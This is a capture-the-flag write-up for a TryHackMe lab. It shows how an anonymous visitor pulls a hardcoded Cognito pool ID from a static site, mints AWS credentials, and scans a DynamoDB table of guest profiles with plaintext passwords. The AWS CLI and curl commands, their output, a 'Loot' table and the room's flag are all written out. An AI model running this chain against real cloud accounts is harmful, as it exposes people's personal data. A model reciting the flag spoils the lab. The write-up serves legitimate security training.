# **Complimentary**

Room: http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/

Author: `xG//05t`  
Date: July 30, 2026

> **Disclaimer:** This document is for educational purposes and records work performed against an authorized TryHackMe lab target. Do not run these techniques against infrastructure you do not own or have written permission to test.

> **Note:** Credentials issued by the target Cognito pool are temporary and expire one hour after issue. Every access key, secret, and session token in this document is dead. Re-run the `GetId` and `GetCredentialsForIdentity` steps to mint a fresh set.

# **Summary**

The Byte Lotus Wellness app is a static single page site hosted on S3 with no login screen and no backend. It reads guest wellness profiles straight from DynamoDB in the browser. To do that without an account it uses an Amazon Cognito Identity Pool with unauthenticated identities enabled, and the pool ID is hardcoded in the client JavaScript.

Any anonymous visitor can call `GetId` and `GetCredentialsForIdentity` against that pool and receive real signed AWS credentials for the IAM role `complimentary-cognito-unauth-role`. The client only ever issues `GetItem` scoped to a guest ID it generated itself with `Math.random()`, but the role policy also permits `dynamodb:Scan` on the table with no `dynamodb:LeadingKeys` condition tying rows to the caller identity. Client side restraint was the only access control in place.

Scanning `complimentary-GuestWellnessProfiles` returned all five guest records including names, emails, phone numbers, GPS coordinates, and plaintext passwords. The flag `THM{fr33_app_fr33_d4t4!}` sits in the `notes` field of `guest-vip-042`.

# **Attack Chain**

```
[ S3 static site ]
        |
        |  read app.js, no minification, no obfuscation
        v
[ Hardcoded Cognito Identity Pool ID + region + table name ]
        |
        |  cognito-identity:GetId               (unsigned, no credentials)
        v
[ IdentityId: us-east-1:4d571309-... ]
        |
        |  cognito-identity:GetCredentialsForIdentity   (unsigned)
        v
[ STS creds: arn:aws:sts::332173347248:assumed-role/
              complimentary-cognito-unauth-role ]
        |
        |  intended path: dynamodb:GetItem on own guest_id
        |  actual grant:  dynamodb:Scan, no LeadingKeys condition
        v
[ Full dump of complimentary-GuestWellnessProfiles ]
        |
        v
[ THM{fr33_app_fr33_d4t4!} ]
```

# **1. Recon of the Static Site**

The target returns a single HTML page served by S3. The response headers confirm the hosting:

```bash
curl -s -D - http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/ -o index.html
```

```
HTTP/1.1 200 OK
server: AmazonS3
content-type: text/html
content-length: 1095
```

The page body loads two scripts, the AWS JavaScript SDK from the public CDN and a local `app.js`:

```html
<script src="https://sdk.amazonaws.com/js/aws-sdk-2.1500.0.min.js"></script>
<script src="app.js"></script>
```

There is no login form, no session cookie, and no API endpoint of any kind. The browser talks to AWS directly. That means the credentials have to come from somewhere in the client.

# **2. Pulling the Configuration from app.js**

`app.js` is served unminified with the comments intact:

```bash
curl -s http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/app.js
```

The relevant lines:

```javascript
// No login screen on purpose: every visitor gets "free" AWS guest
// credentials from our Cognito Identity Pool so we can save wellness
// preferences without the friction of an account.

const IDENTITY_POOL_ID = "us-east-1:836c0949-292d-485b-b532-52d5ca7bb688";
const AWS_REGION = "us-east-1";
const TABLE_NAME = "complimentary-GuestWellnessProfiles";

AWS.config.region = AWS_REGION;
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
  IdentityPoolId: IDENTITY_POOL_ID,
});
```

That is the mechanism the room asks for. An Amazon Cognito Identity Pool with unauthenticated identities enabled. It hands temporary AWS credentials to any caller who asks, with no token, no user pool, and no account.

The guest identifier is worth reading too:

```javascript
function guestId() {
  let id = localStorage.getItem("byteLotusGuestId");
  if (!id) {
    id = "guest-" + Math.random().toString(36).slice(2, 10);
    localStorage.setItem("byteLotusGuestId", id);
  }
  return id;
}
```

The `guest_id` is generated in the browser and stored in `localStorage`. It is not an authorization boundary. Nothing server side ever verifies that the caller owns the ID it asks for.

The app then issues a single `GetItem` keyed on that ID:

```javascript
dynamodb.getItem({
  TableName: TABLE_NAME,
  Key: { guest_id: { S: guestId() } },
}, ...);
```

One record, self scoped, by convention only.

# **3. Minting Unauthenticated Credentials**

Both Cognito Identity calls are unsigned APIs. They accept requests with no credentials attached, which is why `--no-sign-request` is required. Without it the CLI refuses to build a request because it has nothing to sign with.

Request an identity from the pool:

```bash
aws cognito-identity get-id \
  --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 \
  --region us-east-1 --no-sign-request
```

```json
{
    "IdentityId": "us-east-1:4d571309-b09c-cc51-3edf-468f0e548350"
}
```

Exchange the identity for credentials:

```bash
aws cognito-identity get-credentials-for-identity \
  --identity-id us-east-1:4d571309-b09c-cc51-3edf-468f0e548350 \
  --region us-east-1 --no-sign-request
```

```json
{
    "IdentityId": "us-east-1:4d571309-b09c-cc51-3edf-468f0e548350",
    "Credentials": {
        "AccessKeyId": "<REDACTED_AWS_ACCESS_KEY_ID>",
        "SecretKey": "<REDACTED_AWS_SECRET_ACCESS_KEY>",
        "SessionToken": "<REDACTED_AWS_SESSION_TOKEN>",
        "Expiration": 1785435482.0
    }
}
```

> **Note:** The same two calls work with `curl` alone, which is useful on a box with no AWS CLI. The service uses the JSON 1.1 protocol and dispatches on the `X-Amz-Target` header.

```bash
curl -s -X POST https://cognito-identity.us-east-1.amazonaws.com/ \
  -H "Content-Type: application/x-amz-json-1.1" \
  -H "X-Amz-Target: AWSCognitoIdentityService.GetId" \
  -d '{"IdentityPoolId":"us-east-1:836c0949-292d-485b-b532-52d5ca7bb688"}'
```

```json
{"IdentityId":"us-east-1:4d571309-b08c-c021-4a00-f56dfbb71168"}
```

```bash
curl -s -X POST https://cognito-identity.us-east-1.amazonaws.com/ \
  -H "Content-Type: application/x-amz-json-1.1" \
  -H "X-Amz-Target: AWSCognitoIdentityService.GetCredentialsForIdentity" \
  -d '{"IdentityId":"us-east-1:4d571309-b08c-c021-4a00-f56dfbb71168"}'
```

```json
{"Credentials":{"AccessKeyId":"ASIA...","Expiration":1.785435539E9,"SecretKey":"...","SessionToken":"..."}}
```

# **4. Loading the Credentials and Identifying the Role**

Export the three values into the environment:

```bash
export AWS_ACCESS_KEY_ID="<REDACTED_AWS_ACCESS_KEY_ID>"
export AWS_SECRET_ACCESS_KEY="<REDACTED_AWS_SECRET_ACCESS_KEY>"
export AWS_SESSION_TOKEN="<REDACTED_AWS_SESSION_TOKEN>"
export AWS_DEFAULT_REGION="us-east-1"
```

A cleaner approach for repeat runs is to write the whole set to a sourceable file:

```bash
aws cognito-identity get-id \
  --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 \
  --region us-east-1 --no-sign-request > id.json

IID=$(python3 -c "import json;print(json.load(open('id.json'))['IdentityId'])")

aws cognito-identity get-credentials-for-identity \
  --identity-id "$IID" --region us-east-1 --no-sign-request > creds.json

python3 - <<'PY' > env.sh
import json
c = json.load(open('creds.json'))['Credentials']
print(f"export AWS_ACCESS_KEY_ID='{c['AccessKeyId']}'")
print(f"export AWS_SECRET_ACCESS_KEY='{c['SecretKey']}'")
print(f"export AWS_SESSION_TOKEN='{c['SessionToken']}'")
print("export AWS_DEFAULT_REGION='us-east-1'")
PY

. ./env.sh
```

Confirm what the credentials map to:

```bash
aws sts get-caller-identity
```

```json
{
    "UserId": "AROAU2VYTBGYCEB4JME2S:CognitoIdentityCredentials",
    "Account": "332173347248",
    "Arn": "arn:aws:sts::332173347248:assumed-role/complimentary-cognito-unauth-role/CognitoIdentityCredentials"
}
```

Account `332173347248` matches the account ID baked into the S3 bucket name. The role is `complimentary-cognito-unauth-role`, which is the unauthenticated role attached to the identity pool.

# **5. Scanning the Full Table**

The app reads one record at a time with `GetItem`, keyed on a `guest_id` the browser generated for itself. That path is a dead end at this stage. `GetItem` requires an exact primary key and no other guest IDs are known yet, so it returns nothing beyond a record already visible in the browser. `Scan` requires no key at all, which makes it the correct first call against the table:

```bash
aws dynamodb scan --table-name complimentary-GuestWellnessProfiles --output json > scan_out.json
```

```
Count: 5 / ScannedCount: 5
```

All five records returned:

```
  guest_id  guest-vibe
  name      Vibe (Move Fast & Break Things)
  email     vibe@hackerholidays.thm
  phone     +1-555-0193
  password  digitaldetox2026
  location  25.2055,55.2733
  notes     Booked the quiet room for his "digital detox." Checked email twice since writing that.

  guest_id  guest-lambo
  name      Lambo (@0xMia)
  email     lambo@hackerholidays.thm
  phone     +1-555-0142
  password  sunkissed88
  location  25.2048,55.2708
  notes     Posted 47 times in three days. Wants everything tagged #ByteLotus for the algorithm.

  guest_id  guest-vip-042
  name      Guest VIP-042
  email     vip042@hackerholidays.thm
  phone     +1-555-0100
  password  escalation_only
  location  25.2048,55.2708
  notes     If you're reading this, the wellness app's guest role can read every profile, not just its own. THM{fr33_app_fr33_d4t4!}

  guest_id  guest-patch
  name      Patch (Have You Tried Turning It Off)
  email     patch@hackerholidays.thm
  phone     +1-555-0159
  password  haveyoutriedrestarting
  location  25.2030,55.2690
  notes     Filed three tickets about this app. All closed as "resolved" by VERA.

  guest_id  guest-ponzi
  name      Ponzi (Satoshi_Probably)
  email     ponzi@hackerholidays.thm
  phone     +1-555-0187
  password  notmykeys1
  location  25.2011,55.2701
  notes     Checks his portfolio 34 times a day. Brought three devices for "redundancy."
```

Pull the flag directly:

```bash
grep -o 'THM{[^}]*}' scan_out.json
```

```
THM{fr33_app_fr33_d4t4!}
```

The IAM policy behind the unauthenticated role grants `dynamodb:Scan` on the table alongside `dynamodb:GetItem`, and carries no `dynamodb:LeadingKeys` condition restricting rows to `${cognito-identity.amazonaws.com:sub}`. Without that condition every identity from the pool reads every row.

> **Note:** For larger tables the result is paginated. Loop on `LastEvaluatedKey` and feed it back as `--starting-token`, or add `--max-items 0` to let the CLI paginate. This table returned everything in one page at five items.

# **6. Mapping the Permission Boundary**

With working credentials in hand, the next question is how far the role reaches beyond the one table. Each call below was issued with the same session:

```bash
aws dynamodb list-tables
aws dynamodb describe-table --table-name complimentary-GuestWellnessProfiles
aws dynamodb put-item --table-name complimentary-GuestWellnessProfiles \
  --item '{"guest_id":{"S":"guest-writetest"}}'
aws s3api list-buckets
aws s3api list-objects-v2 --bucket complimentary-wellness-app-332173347248
aws iam list-roles
aws lambda list-functions
aws secretsmanager list-secrets
aws ssm describe-parameters
aws cognito-identity list-identities \
  --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 --max-results 5
```

Results:

```
[-] dynamodb:ListTables              AccessDeniedException
[-] dynamodb:DescribeTable           AccessDeniedException
[-] dynamodb:PutItem                 AccessDeniedException
[-] s3:ListAllMyBuckets              AccessDenied
[-] s3:ListBucket                    AccessDenied
[-] iam:ListRoles                    AccessDenied
[-] lambda:ListFunctions             AccessDeniedException
[-] secretsmanager:ListSecrets       AccessDeniedException
[-] ssm:DescribeParameters           AccessDeniedException
[-] cognito-identity:ListIdentities  AccessDeniedException
```

The role is read only and scoped to the single table. No write, no lateral movement, no credential discovery. The blast radius is the guest profile data, which is enough given the contents.

# **Loot**

| guest_id | name | email | phone | password | location |
|---|---|---|---|---|---|
| `guest-lambo` | Lambo (@0xMia) | lambo@hackerholidays.thm | +1-555-0142 | `sunkissed88` | 25.2048,55.2708 |
| `guest-vip-042` | Guest VIP-042 | vip042@hackerholidays.thm | +1-555-0100 | `escalation_only` | 25.2048,55.2708 |
| `guest-patch` | Patch | patch@hackerholidays.thm | +1-555-0159 | `haveyoutriedrestarting` | 25.2030,55.2690 |
| `guest-ponzi` | Ponzi (Satoshi_Probably) | ponzi@hackerholidays.thm | +1-555-0187 | `notmykeys1` | 25.2011,55.2701 |
| `guest-vibe` | Vibe | vibe@hackerholidays.thm | +1-555-0193 | `digitaldetox2026` | 25.2055,55.2733 |

Infrastructure captured:

| Item | Value |
|---|---|
| AWS account | `332173347248` |
| Region | `us-east-1` |
| Identity Pool | `us-east-1:836c0949-292d-485b-b532-52d5ca7bb688` |
| Unauth role | `arn:aws:sts::332173347248:assumed-role/complimentary-cognito-unauth-role` |
| DynamoDB table | `complimentary-GuestWellnessProfiles` |
| S3 bucket | `complimentary-wellness-app-332173347248` |

# **Flag**

```
THM{fr33_app_fr33_d4t4!}
```

Recovered from the `notes` attribute of `guest-vip-042`.
